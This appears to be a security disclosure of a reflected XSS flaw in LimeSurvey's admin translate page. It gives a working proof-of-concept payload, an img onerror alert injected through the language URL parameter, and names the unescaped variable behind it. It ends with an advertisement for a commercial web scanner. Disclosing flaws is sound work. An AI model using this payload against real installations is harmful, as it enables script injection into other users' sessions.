### 1. Summary
A Reflected-XSS vulnerability has been descoverd in LimeSurvey by xcuter

### 2. Payloads
`http://xxxxxx.com/limesurvey/index.php/admin/translate/sa/index/surveyid/336819/lang/en'<xss_start><img src=1 onerror=alert('vulnerable')>`

### 3. Images
* Proof
[![](https://github.com/kbgsft/vuln-limesurvey/blob/master/1.XSS_Proof.png)](https://github.com/kbgsft/vuln-limesurvey/blob/master/1.XSS_Proof.png?raw=true)

* Response html SourceCode
[![](https://github.com/kbgsft/vuln-limesurvey/blob/master/2.ResponseSourceCode.png)](https://github.com/kbgsft/vuln-limesurvey/blob/master/2.ResponseSourceCode.png?raw=true)

* Vulnerable PHP Code
[![](https://github.com/kbgsft/vuln-limesurvey/blob/master/3.vulnerabileCode.png)](https://github.com/kbgsft/vuln-limesurvey/blob/master/3.vulnerabileCode.png?raw=true)

    _**{$tolang}**_ in line 6 is vulnerable.

### 4. How to find this vulnerability?
The "Web Security Checker" automatically diagnoses vulnerabilities in Web services.
It can diagnose the following vulnerabilities : SQL Injection, XSS, LFI, RFI, SSRF, File Upload, File Download, XXE, Command Injection, File management, Direcroty Listing, Source Code Disclosure, URL Redirection, Insecure SSL/TLS, Mixed Content, Specific Vulnerabilities(CVE-2014-6271 ShellShock, etc.)

> https://www.ncloud.com/product/security/webSecurityChecker


### 5. Discoverer
- Kang Bong Goo( xcuter ) in NBP( NAVER BUSINESS PLATFORM )
- Security Engineer
- Service : https://www.ncloud.com, https://www.naver.com
![](https://nil.naver.com/m?s=naver_blog&c=xcuter&r=https%3A%2F%2Fgithub.com%2Fkbgsft%2Fvuln-limesurvey%2Fwiki%2FReflected-XSS-in-LimeSurvey-3.19.1-by-xcuter&l=ko-KR&v=1.0.7&u=http%3A%2F%2Fblog.naver.com%2Fxcuter%2F221678900831&m=90000003_00000000000000339B8D1E87&d1=IT%25C2%25B7%25EC%25BB%25B4%25ED%2593%25A8%25ED%2584%25B0&o1=1&f=1&h=cv&ec=post_view&ea=&el=&ev=&t=1571359218811)
![](https://nil.naver.com/m?s=naver_blog&c=n_cloudplatform&r=https%3A%2F%2Fgithub.com%2Fkbgsft%2Fvuln-limesurvey%2Fwiki%2FReflected-XSS-in-LimeSurvey-3.19.1-by-xcuter&l=ko-KR&v=1.0.7&u=http%3A%2F%2Fblog.naver.com%2Fn_cloudplatform%2F2221653048967&m=90000003_00000000000000339B8D1E87&d1=IT%25C2%25B7%25EC%25BB%25B4%25ED%2593%25A8%25ED%2584%25B0&o1=1&f=1&h=cv&ec=post_view&ea=&el=&ev=&t=1571349218616)